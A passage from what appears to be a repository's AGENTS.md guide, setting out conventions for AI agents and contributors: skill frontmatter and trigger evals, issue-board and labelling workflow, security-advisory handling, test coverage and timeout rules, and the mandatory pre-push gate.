   **malformed YAML**, which loads the body with an _empty_ description, so
   `/skill-name` still works and a manual spot check passes while the skill can
   never auto-fire again. An unquoted colon in a description is enough — and so
   is an unquoted **`#`**, which YAML reads as a comment and which truncates the
   description _silently_ from that point on rather than emptying it. `board-ops`
   shipped that way: `Covers board #28 (v2) and board #11 (v1), their
node/field/option IDs, and the option-deletion hazard` was cut at `#28`, so 90
   characters — including both board numbers — were absent from the listing while
   every check stayed green, because a truncated description is still a non-empty
   one. **Quote any description containing `#` or `:`.** It also
   runs `claude plugin validate` — the authoritative schema — when the installed
   CLI is **exactly** the pinned version, and otherwise says so and moves on.
   That best-effort hand-off keeps `validate` fast and offline, but it also
   means it usually does not run — so the authoritative check gets a **guaranteed
   step of its own**, `npm run verify:skills:cli`, in `local:gate` and in CI.
   It resolves the CLI rather than hoping for one: an installed CLI **only when
   it matches the pin exactly**, otherwise the pinned package via `npx -y`.
   Exact rather than a floor, because a newer local CLI is a _different_ schema
   from CI's — accepting it would let the same `local:gate` disagree across
   machines, which is what a pin exists to prevent. Both tiers run the same
   script, so they cannot drift either.
   ⚠️ Frontmatter is only read when the opening `---` is the file's **first
   line** — no BOM, no leading blank line.
2. **Every skill declares its invocation mode explicitly.**
   `disable-model-invocation` is **required** on every skill (`true` = reachable
   only by name, `false` = the model may fire it). A skill that is background
   knowledge rather than an action also sets `user-invocable: false`.
   **Default to `false`.** `true` was the original default here, on the argument
   that a procedure with side effects would be typed as `/name` anyway — but
   _invoking_ a skill has no side effects, it loads instructions, and the premise
   is false for anything a user asks for in prose. "Create a PR for #2163" is how
   that work actually starts, and under `true` the model **cannot** reach the
   skill at all: it is absent from the listing and the Skill tool refuses it. The
   costs are asymmetric — a spurious load costs ~250 characters, a missed one
   costs a wrong base branch or an unsigned commit — and the budget has held so
   far (ten of the eleven are model-invoked today and total ~3.9k of 4k, so the
   next addition needs a description trimmed or the budget raised). Reserve
   `true` for a procedure that is genuinely only ever started deliberately —
   `release` is the only one left, because nobody cuts a release by implication.
   ⚠️ **A `true` skill cannot be reached by another skill either.** If a
   model-invocable skill says "see `/board-ops`", that pointer is a dead end for
   the model unless `board-ops` is model-invocable too.
   ⚠️ **Flipping is not free, and the listing budget is not what costs.** Going
   from three model-invoked skills to nine measurably _lowered_ the trigger rate
   of the ones already there: `project-structure` fell from 100% to 0% on two
   cases (n=4) and `testing` from 3/5 to 2/5, while the six new skills all
   measured 100% and every negative case stayed clean. So the ceiling is
   attention, not characters — we were at 2.8k of a 4k budget throughout _that
   experiment_ (it is ~3.9k now; the point is that nothing was near the cap). Adding
   a skill therefore has a cost paid by the _existing_ ones, which only
   `skills:eval` can see. **Re-run the full eval after any flip _or description
   edit_**, not just the changed skill's own cases.
   **How to write a description that fires, and cases that measure it, is
   [`docs/skill-authoring.md`](./docs/skill-authoring.md)** — the case shapes
   that work, the ones that can never pass, and the probe-then-measure loop.
   The lever that works is the description's _shape_. Leading with the actions
   and then enumerating concrete situations ("Use when … ; when … ; when …")
   beats a noun-phrase list of contents: it took `pre-push-gate` from 3/5 to 5/5
   and `testing`'s three cases from 25/50/25% to 100% each (n=4), displacing
   nothing else.
   ⚠️ **`paths` is not a free win.** It looks like the deterministic option, and
   it does gate loading to matching files — but measured against the `testing`
   skill's own eval cases, adding it roughly **halved** the rate at which the same
   skill fired from a conversational prompt (0–50% with `paths`, 33–100%
   without). It also cannot be measured: a prompt-only eval can never exercise a
   path trigger, so shipping `paths` means shipping an untestable claim. Reach
   for it only when the skill is useless outside those files, and say in the PR
   that you accepted that trade.
3. **A model-invoked skill carries committed eval cases** at
   `evals/evals.json` — positives **and negatives**. Seeing a skill fire once tells
   you Claude found it, not that it finds it reliably, and a skill that fires on
   everything is a context regression that nobody notices by hand. `verify:skills`
   requires both kinds — and at least **five** positives, for breadth rather than
   variance: each prompt is scored on its own `passes / RUNS`, so more prompts
   steady nothing, they cover more of the ways someone might reach the skill and
   expose a description that only fires on one narrow phrasing; `npm run skills:eval` actually runs them (it needs the
   selected agent's CLI — `claude` by default, `copilot` with `AGENT=copilot` — and real model calls, so it is deliberately **not** in the gate —
   run it when adding a skill or editing a model-invoked description).
   **The skills serve GitHub Copilot users too, from where they are.** The
   Copilot CLI discovers `.claude/skills/` alongside `.github/skills/`, so a
   Copilot session reaches the same procedures with no second copy — and none
   may be added. `AGENT=copilot npm run skills:eval` measures that side with the
   same cases; one run measures one agent and never folds the two rates together
   (#2397, details in `docs/skill-authoring.md`).
   Two things learned writing the first set, both of which make a case measure
   the wrong thing: a prompt whose answer is **already in this file** is not a
   trigger case — the model answers correctly without the skill, and the case
   reads as a miss; and a prompt naming a concrete file or mechanism
   ("how does the `@inspector/core` alias resolve?") invites a `Read`, which is
   a _better_ answer than a skill. Good cases are "how do I / where does this go"
   questions whose answer is a procedure.
   **A pointer from one skill's body to another is measured by a `chain` case,
   not an `expect` one.** A first-move case can only observe the model's opening
   tool call, so a skill reached only _through_ another scores a clean 100% on
   its direct cases while the hand-off silently never fires (#2204). A chained
   case names the ordered skills one run should load, **ending with the skill
   whose file it lives in** — so the file that goes red is the one belonging to
   the skill that stopped being reached. It runs on a wider turn budget, is
   scored against its own `CHAIN_THRESHOLD`, and is **reported in its own
   column**: a hand-off rate and a first-move rate are not comparable, and
   folding them together would move a headline everyone reads as trigger
   reliability. It counts toward neither the five-positive floor nor the
   negative requirement, and it is only worth writing where the first link's
   body actually points at the target — a chain through a skill that says
   nothing about it is a permanent 0% with no lever.
   ⚠️ **A green chain case proves the second skill LOADED, never that it
   answered.** `testing` -> `test-servers` held 100% while `test-servers`
   documented only the two-process manual path, so a model arriving from an
   integration-test prompt was handed the wrong half of the procedure (#2264).
   When a chain goes green, read the target's body as the caller who arrives
   through the pointer; no number measures that.
   ⚠️ **The gate cannot catch a description that never matches.** `verify:skills`
   checks that a skill is well-formed and that its cases exist; only
   `skills:eval` observes whether it actually fires, and that cannot be gated —
   it spends metered model calls, its result is a hit rate rather than a verdict,
   and it goes red on a rate limit. So the eval is a tuning tool you run
   deliberately, and a case below threshold is a signal, not a build break.
4. **Re-check the listing budget when adding a skill.** Claude Code loads a
   listing of every skill's name and description into context, truncates it when it
   overflows, and drops the least-invoked entries **first** — which are exactly the
   model-invoked skills that must fire on their own. `verify:skills` prints the
   current cost against the budget recorded in `scripts/lib/skill-manifest.mjs`
   (3,900/4,000 characters as of this writing) and fails when it is exceeded. Raise
   the budget deliberately, or tighten a description; each entry is capped at 1,536
   characters regardless, so **put the key use case first**.

One asymmetry that reinforces the rules-vs-recipes split: once invoked, a skill's
content stays in the conversation — but auto-compaction re-attaches only the most
recent invocation of each, under a combined budget, so in a long session the older
ones can be dropped entirely. `AGENTS.md` does not degrade that way. **If a
convention lived solely in a skill body it could vanish mid-session, in exactly
the long tasks where it matters most** — which is why rules stay here.

⚠️ Skills in nested `.claude/skills/` directories below the working directory do
**not** load at startup. Keep everything in the repo-root `.claude/skills/` and
let `paths` do the scoping.

## Issue-driven Work Style

All work is driven by items on the project board. The _recipes_ for the flows
below are in the `issue-create`, `issue-triage`, `board-ops` and `pr-flow`
skills; the rules are here.

- **Before starting work, check the board for the relevant item.**
- **Every board item is a real GitHub issue.** No draft cards. Before creating a new issue, check the board for a matching item — **never create a duplicate**.
  - **The one exception is a GitHub security advisory**, which is tracked by a **draft card** titled `[GHSA-xxxx-yyyy-zzzz] - <summary>`. An advisory is private until it is published, so a real issue would disclose the vulnerability before a fix exists — the thing the whole advisory flow is for. The card is made by hand (no `PROJECT_TOKEN` exists in this org, and `GITHUB_TOKEN` cannot hold `organization projects: write`), and it becomes public tracking **when the reviewed fix is ready to land** — the fix is developed and reviewed in the advisory's private fork, then lands through an ordinary public PR that closes that issue, with normal CI and no ruleset changes; the fix commits become public at merge either way, so the fork buys no secrecy. The trade-off is that the issue makes the card's title and body public before the advisory is, so the body is trimmed first. How depends on the line: a `v2` issue is **converted** from the draft on #28, while a `v1` issue is **filed** on #11 and the #28 draft is deleted, because a draft cannot convert onto another board and a `v1` issue on #28 is a wrong-board card. An advisory affecting both lines produces one issue per line. The `[GHSA-` prefix is load-bearing: it is what the board audit's draft carve-out keys on, so **any other draft card is still a defect to delete**. The flow itself — verifying who owns the code path, accepting, the private fork, landing the fix, publishing — is the `security-advisory` skill. **Accepting and publishing an advisory are outward-facing and stay human-gated; never automate or bulk-apply either.**
- **Only issues go on a board — never PRs.** A PR gets the `v2` label but is tracked through its linked issue's card (via `Closes #N`), not its own board item.
- **Label by version — every issue and every PR, no exceptions.** Exactly one of `v1` (work targeting `v1/main`, the deprecated security-fix-only line) or `v2` (active development; the default for anything new). There is no unlabeled state and no "decide later": an issue with neither label belongs to no version line and is invisible to every version-filtered query. Set it at **create time** (`gh issue create --label v2 …`), never by backfilling. **If the target version isn't obvious, it's `v2`.**
- **Label by type — exactly one of `bug` / `enhancement` / `documentation` / `chore` / `question`** on every issue you create or triage. The version label says which line the work belongs to; the type label says what kind of work it is, and the two are independent. Don't force the binary: pressing a docs task or a dependency pin into `enhancement` degrades it to "not a bug", at which point filtering by it stops telling you anything. A **PR** needs no type label — it is classified through the issue it closes.
- **Every v2 issue you create gets a milestone.** Milestones are _release_ buckets, so pick by when the work ships. Never leave a v2 issue you filed unmilestoned pending a decision. Two exceptions, both deliberate: an issue that arrives **unboarded** stays unmilestoned in `Incoming` until a maintainer approves it — there, the _absence_ of a milestone is the signal; and **every milestone is a v2 release bucket, so a `v1` issue has none to take**. Say so when filing one rather than dropping it in a v2.x bucket.
- **Every v2 board item has a Priority.** Priority is a **board field**, not a label, so an unboarded issue has nowhere to store it. Derive it with the rubric in the `issue-triage` skill rather than asserting it. Board #11 has no Priority field; a v1 issue gets a Status and nothing else.
- **`Incoming` ⇔ no milestone; everything past it ⇔ milestoned — on board #28.** Board #11 is exempt for the reason above: a v1 issue has no bucket to take, so its Status is set on its own and the audit's milestone checks do not apply to it. A `[GHSA-` **advisory draft** on #28 is exempt too, for a different reason: a draft card cannot carry a milestone, so its approval act is **accepting the advisory**, which moves it `Incoming` → `Todo`; its milestone arrives with the public issue when the fix is ready to land. The rest of the invariant is unchanged: assigning the milestone _is_ the approval act, so the two always go together. `Todo` asserts a maintainer signed off, so never park an unreviewed issue there — that erases the distinction and quietly promotes unreviewed work into the queue. An issue created through the documented flow skips `Incoming` entirely, because filing it _was_ the approval.
- **`Done` means the work shipped.** Exactly two things earn a card a place in Done: its **PR merged**, or it is a **parent whose last sub-issue closed**. Anything else — duplicate, won't fix, not planned, obsolete, superseded — means nothing shipped, so the card is **deleted**. Done is read as the record of what a milestone actually delivered; a duplicate sitting there makes that record wrong in a way nobody can detect later. Deleting a card touches the board only — the issue keeps its labels and comments and stays searchable forever.
- **When work begins**, assign the issue to yourself, set Status to **In Progress**, and create the feature branch **in a new git worktree** — never by switching branches in the primary checkout, which concurrent agent sessions share (#2661); remove the worktree once the PR merges. The recipe is the `pr-flow` skill, step 2. **Branch names start with the target version segment** — `v2/fix/2071-oauth-resource-metadata`, `v1/fix/proxy-ssrf-pin` — matching the base branches themselves.
- **When work is complete**, run `npm run format` then `npm run local:gate`, **sign off every commit** (`git commit -s` — the repo-owned `DCO` check, `.github/workflows/dco.yml`, fails a PR on any unsigned commit with no partial credit; it gates merges into `v2/main` as a **required** status check, set by the `v2/main - DCO` repository ruleset (#2621) and pinned to GitHub Actions so only the workflow can satisfy it; a PR showing the check as missing or "expected" is an outage, not a pass), open a PR against the matching base branch with **`Closes #<ISSUE_NUMBER>` as the body's first line**, and set Status to **In Review**.
- **After opening a PR, run a Copilot review loop to exhaustion — unprompted.** Request a review, wait for the round to post _or_ for Copilot's session to end without one, answer every comment, and request again whenever a fix was pushed. Stop on the **first** clean round (no confirming round "just to be sure"), a round holding only out-of-scope findings, or two rounds in a row where Copilot's session ends without posting. **Weigh each finding against the issue the PR closes and decline scope expansion** — pre-existing behavior, new capabilities, and hardening the issue did not ask for — because that is what turns a review cycle into overbuilding. The recipe is the `pr-flow` skill, step 7.
- **Attach screenshots as proof of functionality** for any web-UI or TUI change. Put them in a **`pr-screenshots/`** folder off the repo root — it is **gitignored**, so the images are staged for upload and never committed — and name them for what they show.
- ⚠️ Closing keywords only auto-link and auto-close for PRs targeting the **default branch** (`main`). A v2 PR targets `v2/main`, so `Closes #N` there is only a cross-reference and the card shows no linked PR. **Link it explicitly** with the `addCloseIssueReferences` GraphQL mutation right after opening the PR (recipe in `pr-flow`, step 6). **On merge, manually close the issue and move the card to Done.** Keep the line anyway, so the issues close if/when `v2/main` reaches `main`.
- **If new tasks are discovered during development, create issues** and add them to the board.
- **Pace all GitHub API traffic, reads as well as writes: 1 s between requests, never in parallel, under 80 a minute and 500 an hour, counted over the combined stream.** The secondary limit refuses while `gh api rate_limit` still shows quota (#3045: refused with 2,790 GraphQL points left, after a create, two edits and a read ran about a second apart), and most `gh` calls are GraphQL. After a refusal, wait out `retry-after`, or a minute without one; a refused create can still land, so look before retrying.
  - **Don't read a write back straight away.** A zero exit code already reports success, and an immediate verify read doubles the request rate for nothing. Trust the exit code, or verify once, later, after the batch. A board script that confirms its own edit with one targeted re-read (`board:status`, `board:delete`) _is_ that one verification; don't add another on top.
  - **Look up one item with a targeted query, never a whole listing.** `gh project item-list 28 --limit 2000` pages through the entire board to answer a question about one card, where a targeted lookup is one small request. A full listing is for questions about the whole board (the snapshot, the sweep, the audit), run once, not per card. The targeted queries are in the `board-ops` skill.

### Responding to Code Reviews

When asked to respond to a code review of a PR:

- it is not necessary to implement all suggestions
- **judge each suggestion against the issue the PR closes.** Fix defects in what the PR added; decline, with a reason, suggestions that expand the PR beyond what the issue calls for, and file an issue for any that is worth doing on its own
- you are free to implement suggestions in a different way, or to ignore one if there is a good reason
- after making the changes, respond to each review comment with what was done (or why it was ignored)
- **that response goes in the review comment's own thread — a rollup comment does not discharge it.** Each review comment is a discussion thread with its own resolve state, so a bullet posted elsewhere on the page cannot be connected back to the thread it answers: the thread stays open showing a finding and no reply, and the PR reads as though the review were ignored. Replying does not itself **resolve** a thread — that is a separate act and the reviewer's to make — but it is what makes resolving it defensible. Reply inline first, per comment; then post the PR-level summary **in addition**, because inline replies go hidden once the fix is pushed. A finding in the review's "Suppressed comments" block has no thread to reply into, so the summary is the only place it can be answered — that is the one exception. The `gh` calls are in the `pr-flow` skill, step 8.

## Always test new or modified code

The _procedure_ — where a given test file goes, which command runs it, how to
diagnose a failing gate — is the `testing` skill. These are the rules.

- **Ensure all code has corresponding tests.** New code must clear **≥ 90 on all four dimensions** — lines, statements, functions, and branches — per file. This gate is enforced by each client's `test:coverage` across `clients/web`, `clients/cli`, `clients/tui`, `clients/launcher`, and (experimentally) `clients/mcpdo`, and **CI enforces it**: a PR that drops any file below 90 on any dimension fails. **mcpdo** excludes only true bootstraps from the gate (`src/mcp-bin.ts`, `src/daemon/run.ts` — see `clients/mcpdo/vitest.config.ts`). The node-only surface mcpdo shares with the one-shot CLI (`core/cli/` — handlers, error-handler, OAuth helpers; #2461) is gated by `clients/cli`'s coverage run, whose suites exercise it; see `clients/cli/vitest.config.ts`.
- **A genuinely-unreachable branch is annotated at the source, never waved through by lowering the gate.** Use a justified `/* v8 ignore … -- <reason> */`. Acceptable reasons: happy-dom-inherent paths (Mantine portal mount points, `useMediaQuery` fallbacks, `typeof window` SSR guards); React StrictMode effect-replay blocks; and provably-dead defensive guards (a `?? fallback` for a value the types guarantee non-null, a `Select.onChange` receiving a value outside the allowed list). Reach for it only when the branch is genuinely impossible to exercise.
- **In unit tests that expect error output, suppress it from the console.** That includes a warning a test provokes on purpose: a `warnOnce`-style emitter prints only on its first trigger in a process, so whether an unsuppressed one is noisy depends on test order (#3150 found 16 such sites). A deliberate product warning the test environment triggers on _every_ run (the memory secret store's "Secrets are not written anywhere", the SDK's missing-issuer stamp) gets one setup-level filter or env switch, not a spy per test. Vitest's agent reporter hides a passing test's console, so check with `--reporter=default --silent=false`.
- **Test placement — side-by-side by default, `src/test/` only for what can't be co-located, and the Node clients are different.**
  - **`clients/web`**: `<Name>.test.tsx` **next to the source** — components, hooks, `lib/`, `utils/`. A web-owned test living under `src/test/` instead is a bug. `src/test/` is for the three things that cannot be co-located: tests of the repo-root **`core/`** package (`src/test/core/…`, mirroring the `core/` layout — it lives outside `clients/web/` and has no harness of its own) — **except `core/cli/`**, the Node-only surface the CLI and mcpdo share, whose tests stay in `clients/cli/__tests__/` and whose coverage `clients/cli` gates (#2461); the **`integration`** project (`src/test/integration/…` — _placement is the manifest_, picked up by a folder glob, with no enumeration to keep in sync); and **shared test infrastructure** (`renderWithMantine.tsx`, `setup.ts`, `fixtures/`).
  - **`clients/cli`, `clients/mcpdo`, `clients/tui`, `clients/launcher`**: **all** tests in a top-level **`__tests__/`**, not beside their source. Their `tsconfig.json` excludes `**/*.test.*`, so a co-located test lands in **no** tsconfig project and fails `npm run verify:typecheck-coverage`.
  - **Root tooling**: a `scripts/*.mjs` helper with pure logic gets a sibling `*.test.mjs`. Keep that exact filename — `node --test` silently _skips_ a file its glob misses and still exits 0.
- **Render Ink components through the TUI's own `render`** (`clients/tui/__tests__/helpers/renderTui.tsx`), never `ink-testing-library`'s directly. It is the same function with every frame ANSI-stripped, which is what keeps an assertion on styled text from depending on the ambient environment: Ink writes styling _inside_ the styled run, so `<Text underline>I</Text>nfo` reaches the frame buffer with escapes between `I` and `nfo` and `toContain("Info")` fails. It only bites where chalk emits color — a developer whose shell exports `FORCE_COLOR` — so CI is green on a suite that is broken for them (#2207). A test that genuinely needs the raw bytes reads `stdout.lastFrame()` off the returned instance.
- **Render React components through `renderWithMantine`** (`src/test/renderWithMantine.tsx`); do not hand-roll a bare `MantineProvider`, which skips the project theme and the helper's options and drifts from every other test. Pass the `colorScheme` option to exercise a forced scheme rather than hand-rolling `defaultColorScheme`. Use `renderWithMantineTransitions` **only** when a test must assert mid-flight transition state, and read the long comment on the helper before changing anything about it.
- **The web coverage `include` is a whitelist.** It names `components`/`hooks`/`theme`/`lib`/`utils`/`server` plus the browser-consumed `core/*` runtime, so a module placed **outside** those directories falls out of the gate entirely, silently. Place new modules inside a gated directory. The converse — the run measuring **fewer** files than the `include` declares, as web's did under vitest 5 (418 → 11, still green) — is not silent: `npm run verify:coverage-scope`, the last step of `coverage`, fails naming each missing file (#2709). Fix that by fixing the globs, never by excusing the files. The documented exceptions — `src/App.tsx` and the `src/main.tsx` / `src/index.ts` bootstraps — are called out in a comment on the `include` array itself.

### Test-gate timeouts are chosen values, stated once

**Every wall-clock budget a test gate runs under is a value somebody picked,
and it lives in one place (#2323).** The shared budgets are `TIMEOUTS` and
`INTEGRATION_TIMEOUTS` in `vitest.shared.mts`; all six Vitest projects spread
one of them, and Testing Library's `asyncUtilTimeout` — which no Vitest config
can see — is configured in the web `unit` project's setup file
(`src/test/setup.ts`).
`npm run verify:test-timeouts` resolves each project through Vitest itself and
enforces all of it.

This is not a licence to relax the bar. #1596 settled that: **a test that races
is fixed with fake timers or an awaited condition, never with headroom.** The
complementary case is what these budgets exist for — a test that is correct and
deterministic and is simply cut off, because the number bounding it was a
library default sized for an idle machine rather than for the one this repo is
worked on (three or four concurrent agent sessions in separate worktrees, each
free to run a full `local:gate`). Raising a budget nobody chose hides no race.

- **Raise a budget in the shared object, not at a suite.** A per-suite
  `}, 30_000)` moves one site and leaves every future file where it was — which
  is how five of the six projects came to have no stated budget at all. Delete a
  restatement of the project's own value rather than keeping it in sync.
- **A per-suite raise is right only where the work is genuinely different**, and
  then it says so: real cross-process lock contention (`file-lock.test.ts`), a
  full interactive OAuth round trip (`oauth-interactive.test.ts`). Name the
  constant and state the reason at the site.
- **A rule about what the code _does_ is asserted at runtime, not read out of
  the source.** Both of this section's runtime checks
  (`vitest.setup.shared.mts`, `clients/web/src/test/asyncUtilTimeout.test.ts`)
  began as source scanning in #2334, and the review found a new valid
  JavaScript spelling the scanner missed in five consecutive rounds — each fix
  correct, each making it more parser-shaped, until it carried eight helpers
  doing quote tracking and bracket balancing. Asking the runtime needs no
  spelling to be anticipated and covers cases the scan could not reach at all.
  Reach for `verify:*` when the question is about **configuration**, which a
  tool can be asked to resolve; assert at runtime when it is about behavior.
- **A budget is stated, which is not the same as raised.** Testing Library's
  `asyncUtilTimeout` is pinned at its own default in `src/test/setup.ts`
  because raising it was *measured* and found to buy nothing: #2323's
  three-arm run went red at 5000, and #2335's interleaved re-run on a leased
  machine found no web test that lets a Testing Library wait expire on its
  passing path and no difference between 1000 and 5000 beyond the guard
  refusing the raised value. The hazard the rule guards against is still
  real: a wait that is meant to expire — a test asserting something never
  appears, a poll allowed to run out — spends its whole budget on the happy
  path, so a raise is a proportional cost on exactly those tests. Measure
  before raising a budget that a passing test can spend in full; the
  call-site comment records both runs.
- **An inner budget must be strictly smaller than the budget enclosing it.**
  `waitFor({ timeout: N })` inside a test whose own budget is `N` can never win:
  the test expires first and reports a timeout naming neither the wait nor its
  subject (#2292). So when two bounds cover the same work they must differ, and
  the **inner** one — the one carrying the useful diagnostic — has to be the
  tighter, which is arranged by raising the outer rather than shrinking the
  inner. Both shapes in this repo read that way: `AppRenderer.test.tsx`'s 5s
  `waitFor` inside a 15s test, and `clients/cli/__tests__/e2e.test.ts`'s 15s
  child timer (which kills the process group and names the CLI) inside a 25s
  test. **A helper's default deadline is an inner budget too**, and it is the
  one a budget raise forgets: when #2323 raised the outer budget, no one
  audited the per-call defaults chosen against the old one (#3150). Derive a
  helper default from `TIMEOUTS` rather than restating a number (#3215 fixes
  mcpdo's `runMcp`, whose 15s default ties with the 15s test budget).
- **`retry` stays unset.** A retry turns a load-induced red into a silent green
  on the only pre-push gate this repo has, and hides a real race behind a second
  attempt. `vitest.setup.shared.mts` asserts it **at runtime**, in every
  project, reading the value Vitest resolved for the test — so a per-test
  option, a `describe` option, a project setting and a `--retry` flag all land
  on the same check.
- **`maxWorkers` stays unset — on measurement, not by omission (#2336).** The
  five forks-pool projects inherit `max(availableParallelism() - 1, 1)`; web's
  `storybook` project runs the browser pool, whose own default is
  `max(min(12, availableParallelism() - 1), 1)` and which was not measured (a cap set
  there would apply, so it is not exempt — it just needs its own numbers).
  Capping the forks pool to 4 was
  measured at the leased baseline as +14% wall on the web unit suite and +39%
  on `coverage:web` for zero fewer failures (0 of 18 runs either way), so the
  cap is a permanent solo-run cost. The only thing it moved was one test's 5s
  inner `waitFor` when two sessions ran suites at once — a site to fix, not a
  reason to cap. The numbers, the sibling-session trade and what would reopen
  the question are on the comment in `vitest.shared.mts`; do not add a
  per-project cap without re-running that measurement.
- **The Playwright locator budgets the web smokes use are named constants in
  `scripts/lib/browser-timeouts.mjs`** — raise one there, not at a call site.
  The shared flow helpers (`deep-link-connect.mjs`, `mcp-app-flow.mjs`)
  default to the same constants, so a budget that moves there moves for every
  smoke at once. The process-level budgets are stated the same way in their
  own modules — `DEFAULTS` in `announced-child.mjs` and `render-smoke.mjs`,
  `SCRIPT_PROBE_TIMEOUT_MS` in `pty.mjs` — each with the measurement that
  sized it (#2333).
- **Every CI job declares `timeout-minutes`, sized from observed runs.** It is
  a hung-job guard, not a flake remedy — GitHub runners are not the contended
  machine — so the rule is roughly twice the slowest run observed, rounded up
  to the next five minutes, stated per job in `.github/workflows/main.yml`
  with the range it was read from. A job that starts taking longer gets its
  number raised there, with the new range; the 360-minute default it replaces
  is how a hang blocks a runner for six hours.
- **Do not scale a fixed sleep.** A `setTimeout(r, N)` with no condition is not
  a timeout: it always waits the full window, so raising it slows every passing
  run and still races on a loaded one. Replace one with a condition wait when it
  actually flakes (#2250). The single exception is the transition auto-settle in
  `clients/web/src/test/renderWithMantine.tsx`, whose failure is silent and
  displaced rather than loud and local — and there only its `RAF_SLACK_MS` term
  moves, never the term derived from the component's own animation constant.


## Mandatory pre-push gate

- **ALWAYS run `npm run format` before committing.** The **root** `format` auto-fixes `core/`, the root `scripts/` tooling, the root shared surface, and every client's scope in one shot. `validate` runs the non-fixing `format:check` and will fail in CI on any unformatted file, so run the auto-fixer first rather than letting `format:check` catch it.
- **`npm run local:gate` is the mandatory pre-push command.** It runs **every check** `.github/workflows/main.yml` runs, plus one local-only step, so a green run here is the strongest predictor of a green CI this repo has: every check CI applies has already passed on your machine. It is not a proof — CI runs on a different OS and, since #2341, runs each client's suite bare where the gate runs it only instrumented — so the one residual is a test that passes *only* when slowed down, which is a race (#1596) to fix, never headroom to keep. Expect several minutes.
- **The gate runs each client's test suite once, instrumented; CI runs it twice (#2341).** CI's `build` job runs the bare `test` inside `validate` and its parallel `coverage` job runs `test:coverage`, which costs CI no wall clock. Serially in one process the bare pass was ~80s of a ~370s gate, re-running exactly the files the coverage pass runs a few minutes later — so the gate calls **`local:validate`**, which is `validate` minus each client's `test` leg (every client's `validate` is `check && test`, and `local:validate` runs the `check` half). "Every check" is therefore a claim about checks, not invocations, and it holds because `@vitest/coverage-v8` collects coverage from V8's own profiler (`Profiler.takePreciseCoverage`) and rewrites no source: a test file sees identical code either way, and the instrumented run is only *slower*, which makes it the stricter of the two for the failure class this repo actually sees (a correct test cut off under load). A test that passed only *because* it ran slower would be a race — #1596's class, a defect wherever it surfaces — and CI's bare pass still runs it. **`npm run validate` is unchanged**, because CI runs it directly and it is the inner-loop check; `verify:*` guards that ask "is this reachable from `validate`" are unaffected. `local:validate` lives in the `local:` namespace so the workflow guard keeps it out of CI by construction.
- **`npm run validate` is the fast inner-loop check and is NOT an acceptable substitute.** It runs `test`, not `test:coverage`, so it does **zero** coverage gating, no smokes, and no Storybook tests. Skipping the gate is how a push passes every fast local check and still fails CI.
- **Concurrent gates queue; they do not overlap.** `local:gate` takes a machine-wide lease (`scripts/gate-lease.mjs`, #2339) so a gate started in a second worktree waits for the first rather than running alongside it, and queued gates start in arrival order (#2473). Overlap is not merely slow — the web smokes bind fixed ports, so two gates reaching the same smoke together go red on a diff that cannot have caused it (measured: one of two concurrent gates failed at 279s on port 6298 while a quiet gate passed in 257s). The wait names the holder and its worktree; a holder that dies releases within 30s (unless its lock directory cannot be removed, in which case the wait runs to its 45-minute cap and names the path); `INSPECTOR_SKIP_GATE_LEASE=1` bypasses it, which is for a measurement that _needs_ contention, never for getting a result sooner — the queued run finishes sooner anyway.
- There is deliberately **no `npm run ci`** — that name collided with the `npm ci` built-in, which clean-installs from the lockfile and does not run this script.
- What each stage covers, and why one of them is local-only, is [`docs/quality-gate.md`](./docs/quality-gate.md); how to diagnose a failing stage is the `pre-push-gate` skill.

## Waiting on long-running work

**When you are waiting for something to finish, arm a notifier and stop. Never spend turns polling.** The harness re-invokes you when a backgrounded task exits, so a per-turn `echo ok`, or a per-turn `tail`/`grep` of a log, delivers nothing the notification would not have delivered anyway. It burns turns and tokens, it pushes the actual work further from the top of the context window in exactly the long sessions where that hurts most, and it buries the verdict under dozens of identical no-op turns so nobody reading back can find where the run actually landed. Waiting out one `local:gate` run cost ~80 consecutive no-op turns on #2250 while a completion notifier for that very process was already armed.

Pick by how many notifications the wait needs:

- **One — "tell me when this finishes."** Background the command itself, or a single `until` loop that exits on the condition. The `local:gate` run and a Copilot review round are both this shape.
- **Many — "tell me on each occurrence."** A `Monitor` over a stream that emits one line per event.

**The one genuine exception is state the harness cannot observe** — a CI run, a remote review queue, an external job. That does need polling. But the poll belongs **inside a single backgrounded loop that exits when the condition holds**, not spread one call per turn across the conversation. Set its interval from how fast the state actually changes: 30s or more for a remote API, and one check for an eight-minute CI run rather than eight.

⚠️ **If a notifier is already armed, that settles it — wait.** Re-checking by hand alongside a watcher that is watching the same condition is the polling this rule forbids, dressed as diligence.

## Build output is never a gate target

**No gate — lint, format, or typecheck — may read generated output.** The gated surface is first-party source only: `clients/*/src`, `clients/*/__tests__`, `clients/web/{server,.storybook}`, each client's top-level configs, `core/`, `test-servers/src`, `scripts/`, and the root shared files. Everything a build writes is out of scope: `clients/*/build` (the tsdown/tsc bundles), `clients/web/dist` (the Vite SPA), `clients/web/storybook-static`, `clients/*/coverage`, `test-servers/build`, `core/**/{build,dist}`, and any `*.tsbuildinfo`. Each scope states this itself — `globalIgnores([...])` in every `eslint.config.js`, the `format`/`format:check` globs in each `package.json`, and a tsconfig `include` that names source directories rather than the package root.

Why it matters, given that these paths are all gitignored and the findings are usually warnings:

- **It reports defects nobody can fix.** A bundle vendors third-party code, so a rule that fires inside it names a problem in someone else's source. `clients/web` shipped this for a while: `build` was missing from its `globalIgnores` while its three sibling clients had it, so the client's _only_ lint output was an unused-`eslint-disable` warning from inside the vendored `undici` (#2043).
- **A warning becomes a gate failure without warning.** `reportUnusedDisableDirectives` is a warning by default and a rule promotion — or any new rule a bundled dependency happens to trip — turns it into a `validate` failure on a file nobody wrote. #1959 (enabling `no-floating-promises` across all five scopes) is exactly that kind of change.
- **It trains people to skim the channel.** A scope whose lint is never clean has no signal left in it, and the real warning added later lands where everyone has learned to look past.
- **It is wasted work on every run.** `lint` runs inside `validate`, the fast inner-loop check, and the web runner bundle alone is ~1.2MB of generated JS.

The two coverage guards do **not** catch this, and adding a third is not the fix. `verify:format-coverage` and `verify:typecheck-coverage` assert that first-party source is _covered_; neither asserts that generated output is _excluded_ — an asymmetry that is deliberate, since a guard can't distinguish "generated" from "source" without being told, and the ignore lists are already that statement. So this class drifts silently and the check is a human one: **when a build starts writing to a new location, add it to that scope's ignore list in the same change.** The reverse of the guards' rule also holds — never widen an ignore to silence a finding in first-party code, and never add a build directory to a tsconfig `include` to make a generated `.d.ts` resolve (import the source, or fix the build's types).

## Lint has no warning tier

**Every `lint` script runs with `--max-warnings 0`, so a warning fails `validate` exactly as an error does (#2085).** All six scopes carry the flag — each of `clients/{web,cli,tui,launcher}`'s `eslint .`, plus the root's `lint:core` and `lint:shared`.

